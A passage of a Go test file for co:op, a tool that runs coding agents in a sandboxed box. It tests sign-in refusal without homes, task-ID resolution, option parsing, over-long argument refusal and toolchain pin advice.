	want := "Claude Code cannot sign in with COOP_HOMES=0 — co:op connects the agent's account through its home in the box, and COOP_HOMES=0 keeps that home out. — Run it with COOP_HOMES=1, the default."
	for _, tc := range []struct {
		egress  string
		refused bool
	}{{"open", true}, {"none", false}} {
		t.Run(tc.egress, func(t *testing.T) {
			saved := os.Stdin
			os.Stdin = nullStdin(t)
			t.Cleanup(func() { os.Stdin = saved })
			dir := t.TempDir()
			calls, shim := filepath.Join(dir, "calls"), filepath.Join(dir, "runtime")
			if err := os.WriteFile(shim, []byte("#!/bin/sh\nprintf '%s\\n' \"$*\" >> "+strconv.Quote(calls)+"\n"), 0o755); err != nil {
				t.Fatal(err)
			}
			// Homes stays false, as COOP_HOMES=0 leaves it.
			cfg := &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir(), HomeInBox: "/home/node", BoxHome: t.TempDir(),
				BaseImage: "test-base", ImageOverride: "test-image", Shell: "bash"}
			cfg.SetEgress(tc.egress)
			a := &app{cfg: cfg, rt: runtime.Runtime{Name: shim}, rtSet: true}
			var code int
			var err error
			out := captureStderr(t, func() { code, err = a.runInBox([]string{"claude"}, "claude", nil) })
			started := slices.ContainsFunc(strings.Split(readFileString(calls), "\n"), func(line string) bool { return strings.HasPrefix(line, "run ") })
			switch {
			case tc.refused && (code != 1 || err == nil || err.Error() != want || started):
				t.Errorf("open run without homes = (%d, %v), box started %v; want 1 and %q before the box\n%s", code, err, started, want, out)
			case !tc.refused && (code != 0 || err != nil || !started):
				t.Errorf("offline run without homes = (%d, %v), box started %v; want it to start\n%s", code, err, started, out)
			}
		})
	}
}

// pipedStdin is a pipe that already holds data and is closed for writing, as `printf … |` hands it over.
func pipedStdin(data string) func(t *testing.T) *os.File {
	return func(t *testing.T) *os.File {
		r, w, err := os.Pipe()
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { r.Close() })
		if _, err := w.WriteString(data); err != nil {
			t.Fatal(err)
		}
		if err := w.Close(); err != nil {
			t.Fatal(err)
		}
		return r
	}
}

// fileStdin is a regular file opened for reading, as `< file` hands it over.
func fileStdin(data string) func(t *testing.T) *os.File {
	return func(t *testing.T) *os.File {
		path := filepath.Join(t.TempDir(), "input")
		if err := os.WriteFile(path, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
		f, err := os.Open(path)
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { f.Close() })
		return f
	}
}

// nullStdin is /dev/null, as a script or test harness hands over no input.
func nullStdin(t *testing.T) *os.File {
	f, err := os.Open(os.DevNull)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { f.Close() })
	return f
}

// --review-task takes a whole ID; a part of one is answered with the ID it fits.
// --task names the work, so a mistyped, finished or parked task is refused before anything starts.
func TestLoopResolvesChosenTasksBeforeStarting(t *testing.T) {
	cfg := &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir()}
	signInCred(t, cfg, "claude", "default")
	for _, task := range []struct{ state, id string }{
		{tasks.StateTodo, "2026-11-03-next"},
		{tasks.StateInProgress, "2026-11-02-open"},
		{tasks.StateDone, "2026-11-01-shipped"},
		{tasks.StateBlocked, "2026-11-04-parked"},
	} {
		dir := filepath.Join(cfg.RepoOverride, ".agent/tasks", task.state, task.id)
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dir, "task.md"), []byte("# "+task.id+"\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	for _, tc := range []struct {
		name string
		args []string
		want string
	}{
		{"unknown", []string{"claude", "--task", "nosuch"}, "No task matches \"nosuch\""},
		{"part of an ID", []string{"claude", "--task", "next"}, "--task 2026-11-03-next"},
		{"done", []string{"claude", "--task", "2026-11-01-shipped"}, "Task \"2026-11-01-shipped\" is done"},
		{"blocked", []string{"claude", "--task", "2026-11-04-parked"}, "Task \"2026-11-04-parked\" is blocked"},
		{"twice", []string{"claude", "--task", "2026-11-03-next", "--task", "2026-11-03-next"}, "more than once"},
		{"with a count", []string{"claude", "--task", "2026-11-03-next", "--max-tasks", "2"}, "--max-tasks"},
		{"with review only", []string{"claude", "--task", "2026-11-03-next", "--review-only"}, "--review-only"},
		{"no value", []string{"claude", "--task"}, "--task"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			code, err := (&app{cfg: cfg}).cmdLoop(tc.args)
			if code != 2 || err == nil {
				t.Fatalf("cmdLoop(%q) = (%d, %v), want exit 2", tc.args, code, err)
			}
			if got := usageBlock(t, err); !strings.Contains(got, tc.want) {
				t.Fatalf("refusal =\n%s\nwant it to hold %q", got, tc.want)
			}
		})
	}
	for _, ids := range [][]string{{"2026-11-03-next"}, {"2026-11-02-open", "2026-11-03-next"}} {
		if code, err := resolveOnlyTasks(cfg.RepoOverride, []string{".agent/tasks"}, ids); code != 0 || err != nil {
			t.Errorf("resolveOnlyTasks(%q) = (%d, %v), want accepted", ids, code, err)
		}
	}
}

// A fork's continue command repeats every --task; one that merged since is skipped, not refused.
func TestDropDoneTasksSkipsOnlyDoneTasks(t *testing.T) {
	repo := t.TempDir()
	for state, id := range map[string]string{tasks.StateDone: "2026-11-01-merged", tasks.StateTodo: "2026-11-02-next"} {
		dir := filepath.Join(repo, ".agent/tasks", state, id)
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dir, "task.md"), []byte("# "+id+"\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	open, skipped, err := dropDoneTasks(repo, []string{".agent/tasks"}, []string{"2026-11-01-merged", "2026-11-02-next", "missing"})
	if err != nil || !slices.Equal(open, []string{"2026-11-02-next", "missing"}) || !slices.Equal(skipped, []string{"2026-11-01-merged"}) {
		t.Fatalf("dropDoneTasks = %v %v %v", open, skipped, err)
	}
}

func TestLoopReviewTaskNamesTheWholeID(t *testing.T) {
	cfg := &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir()}
	signInCred(t, cfg, "claude", "default")
	dir := filepath.Join(cfg.RepoOverride, ".agent/tasks", tasks.StateDone, "2026-11-01-shipped")
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "task.md"), []byte("# shipped\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	_, err := (&app{cfg: cfg}).cmdLoop([]string{"claude", "--review-task", "shipped"})
	if err == nil || !strings.Contains(err.Error(), "--review-task 2026-11-01-shipped") {
		t.Errorf("a part of an ID = %v, want its whole ID named", err)
	}
}

// The loop's and eval run's value options take --name=value like every other value option of the
// same commands. They were once refused as unknown, with the rejected command as the suggestion.
func TestLoopAndEvalRunTakeTheEqualsForm(t *testing.T) {
	_, _, _, _, _, _, spaced, _, err := parseLoopArgs([]string{"claude", "--max-tasks", "5"}, false)
	if err != nil {
		t.Fatal(err)
	}
	_, _, _, _, _, _, equals, _, err := parseLoopArgs([]string{"claude", "--max-tasks=5"}, false)
	if err != nil || equals != spaced || equals != 5 {
		t.Fatalf("--max-tasks=5 = %d, %v; want %d", equals, err, spaced)
	}
	if _, _, _, _, _, _, _, _, err := parseLoopArgs([]string{"claude", "--max-tasks="}, false); err == nil {
		t.Fatal("an empty --max-tasks= was accepted")
	}
	suite, targets, spacedOpts, err := parseEvalRunArgs([]string{"core", "codex", "--timeout", "35m", "--jobs", "2", "--repeat", "3"})
	if err != nil {
		t.Fatal(err)
	}
	suite2, targets2, equalsOpts, err := parseEvalRunArgs([]string{"core", "codex", "--timeout=35m", "--jobs=2", "--repeat=3"})
	if err != nil || suite2 != suite || !slices.Equal(targets2, targets) || !reflect.DeepEqual(equalsOpts, spacedOpts) {
		t.Fatalf("equals form = %q %v %+v, %v; want %q %v %+v", suite2, targets2, equalsOpts, err, suite, targets, spacedOpts)
	}
	if _, _, _, err := parseEvalRunArgs([]string{"core", "codex", "--jobs="}); err == nil {
		t.Fatal("an empty --jobs= was accepted")
	}
}

// Linux refuses such an argument inside the box, where the run printed only
// "argument list too long". The refusal comes before any setup.
func TestLaunchRefusesAnArgumentLinuxCannotTake(t *testing.T) {
	long := strings.Repeat("x", 131072)
	for _, tc := range []struct {
		argv           []string
		headline, says string
	}{
		{[]string{"run", "--", "bash", "-c", long}, "Argument 2 of bash is too long", "coop run -- bash script.sh"},
		{[]string{"run", "--egress", "offline", "bash", "-c", long}, "Argument 2 of bash is too long", "coop run -- bash script.sh"},
		{[]string{"claude", "-p", long}, "Argument 2 of coop claude is too long", "in a file"},
		{[]string{"codex", "--", "exec", long}, "coop codex is too long", "in a file"},
	} {
		a, repo := servicesProject(t, "", "")
		a.cfg.LocalDir, a.argv = t.TempDir(), tc.argv
		before := directoryListing(t, repo, a.cfg.LocalDir)
		var code int
		var err error
		switch tc.argv[0] {
		case "run":
			code, err = a.cmdRun(tc.argv[1:])
		default:
			code, err = a.runAgentCommandInBox(tc.argv[0], nil, tc.argv[1:], "")
		}
		var usage *ui.UsageError
		if code != 2 || !errors.As(err, &usage) || !strings.Contains(usage.Headline, tc.headline) || !strings.Contains(usage.Error(), "has 131072 bytes") || !strings.Contains(usage.Error(), tc.says) {
			t.Errorf("%q: %d %.400v", tc.argv[:len(tc.argv)-1], code, err)
		}
		if after := directoryListing(t, repo, a.cfg.LocalDir); after != before {
			t.Errorf("%q set something up:\n%s", tc.argv[:len(tc.argv)-1], after)
		}
	}
}

func TestSetupCompanionTools(t *testing.T) {
	for _, tc := range []struct{ language, pin, name string }{{"Java", "maven 3.9.9", "Maven"}, {"Elixir", "erlang 28.0", "Erlang"}} {
		missing := []scaffold.Toolchain{{Name: tc.language, Pins: []string{tc.pin}}}
		if headline := lacksHeadline(missing); headline != "This project's box has no "+tc.name {
			t.Error(headline)
		}
		if action := toolchainAction(missing); action.title != "Add "+tc.name+" to the box" {
			t.Error(action.title)
		}
	}
}

func TestPinCommandKeepsLastLine(t *testing.T) {
	repo := t.TempDir()
	writeSetupFile(t, repo, ".tool-versions", "node 22.12.0")
	writeSetupFile(t, repo, "go.mod", "module app\n\ngo 1.24.0\n")
	action := toolchainAction(scaffold.Toolchains(repo, []string{"go"}))
	a := &app{cfg: &config.Config{}}
	row := toolRowJSON{Name: "Go"}
	a.toolAdvice(repo, ".agent/Dockerfile", "coop build").fill(&row)
	if len(row.Next) == 0 || len(action.actions) == 0 || action.actions[0] != row.Next[0] {
		t.Fatalf("%+v %+v", action, row)
	}
	cmd := exec.Command("sh", "-c", row.Next[0])
	cmd.Dir = repo
	if err := cmd.Run(); err != nil {
		t.Fatal(err)
	}
	if got, err := os.ReadFile(filepath.Join(repo, ".tool-versions")); err != nil || string(got) != "node 22.12.0\ngolang 1.24.0\n" {
		t.Fatalf("got %q, %v", got, err)
	}
}
